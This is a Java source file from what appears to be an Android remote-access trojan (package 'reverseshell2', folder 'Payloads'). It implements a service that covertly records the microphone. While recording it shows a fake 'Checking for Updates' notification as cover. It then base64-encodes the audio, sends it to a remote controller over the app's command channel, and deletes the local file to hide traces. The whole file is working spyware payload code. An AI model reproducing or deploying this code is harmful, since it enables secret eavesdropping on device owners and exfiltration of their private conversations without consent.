package com.example.reverseshell2.Payloads;

import android.app.Notification;
import android.app.Service;
import android.content.Intent;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.IBinder;
import android.util.Base64;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import com.example.reverseshell2.R;
import com.example.reverseshell2.functions;
import com.example.reverseshell2.proto;

import java.io.BufferedInputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;

public class audioManager extends Service {

    static String TAG = "audioManagerClass";
    static final long MAX_TRANSFER = 16L * 1000 * 1000;
    static File audiofile = null;
    MediaRecorder mRecorder = null;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // START_STICKY restarts deliver a null intent: that used to NPE here
        if (intent == null || intent.getStringExtra("ins") == null) {
            stopForeground(true);
            stopSelf();
            return START_NOT_STICKY;
        }
        String ins = intent.getStringExtra("ins");
        if (ins.equals("startFore")) {
            functions.createNotiChannel(getApplicationContext());
            Notification notification = new NotificationCompat.Builder(getApplicationContext(), "channelid")
                    .setContentTitle("Checking for Updates")
                    .setContentText("Fetching")
                    .setSmallIcon(R.drawable.ic_launcher_foreground)
                    .setProgress(0, 0, true)
                    .build();
            startForeground(4321, notification);
            startRecording();
        } else if (ins.equals("stopFore")) {
            // started via startForegroundService: claim the foreground slot
            // before stopping or O+ throws "did not call startForeground"
            functions.createNotiChannel(getApplicationContext());
            Notification notification = new NotificationCompat.Builder(getApplicationContext(), "channelid")
                    .setContentTitle("Checking for Updates")
                    .setContentText("Fetching")
                    .setSmallIcon(R.drawable.ic_launcher_foreground)
                    .setProgress(0, 0, true)
                    .build();
            startForeground(4321, notification);
            stopRecording();
        }
        return START_NOT_STICKY;
    }

    public void startRecording() {
        try {
            File outputDir = getApplicationContext().getCacheDir();
            audiofile = File.createTempFile("sound", ".m4a", outputDir);
        } catch (IOException e) {
            e.printStackTrace();
            Log.e(TAG, "cache dir access error");
            proto.sendAsync("Error in getting Audio Data");
            stopForeground(true);
            stopSelf();
            return;
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            mRecorder = new MediaRecorder();
            try {
                mRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
                // AAC in an MPEG-4 container is a real .m4a (the old AMR-NB
                // stream was mislabeled .mp3 on the server side)
                mRecorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
                mRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
                mRecorder.setOutputFile(audiofile);
                mRecorder.prepare();
                mRecorder.start();
                proto.sendAsync("Started Recording Audio");
            } catch (IOException | RuntimeException e) {
                e.printStackTrace();
                proto.sendAsync("Error in getting Audio Data");
                releaseRecorder();
                stopForeground(true);
                stopSelf();
            }
        } else {
            proto.sendAsync("Lower Android SDK Cant Record Audio");
            stopForeground(true);
            stopSelf();
        }
    }

    public void stopRecording() {
        if (mRecorder != null) {
            boolean stopped = true;
            try {
                mRecorder.stop();
            } catch (IllegalStateException e) {
                stopped = false;
                proto.sendAsync("Audio Service Not Started");
            }
            releaseRecorder();
            if (stopped && audiofile != null && audiofile.length() != 0 && audiofile.exists()) {
                sendData(audiofile);  // worker reads, sends, then deletes the file
            } else if (stopped) {
                proto.sendAsync("Error in getting Audio Data");
                if (audiofile != null) {
                    audiofile.delete();
                }
            }
            stopForeground(true);
            stopSelf();
        } else {
            proto.sendAsync("Audio Service Not Started");
            stopForeground(true);
            stopSelf();
        }
    }

    private void releaseRecorder() {
        if (mRecorder != null) {
            try {
                mRecorder.reset();
                mRecorder.release();
            } catch (RuntimeException e) {
                e.printStackTrace();
            }
            mRecorder = null;
        }
    }

    /** Read, encode, send, delete -- all on one worker (delete-after-read). */
    private void sendData(final File file) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                if (file.length() > MAX_TRANSFER) {
                    proto.sendAsync("Audio file too large to transfer");
                    file.delete();
                    return;
                }
                byte[] data = new byte[(int) file.length()];
                try {
                    BufferedInputStream buf = new BufferedInputStream(new FileInputStream(file));
                    int got = 0;
                    while (got < data.length) {
                        int n = buf.read(data, got, data.length - got);
                        if (n < 0) {
                            break;
                        }
                        got += n;
                    }
                    buf.close();
                    String encodedAudio = Base64.encodeToString(data, Base64.DEFAULT);
                    proto.sendAsync("stopAudio");
                    proto.sendAsync(encodedAudio);
                } catch (Exception e) {
                    e.printStackTrace();
                    proto.sendAsync("Error in getting Audio Data");
                } finally {
                    file.delete();
                }
            }
        }).start();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
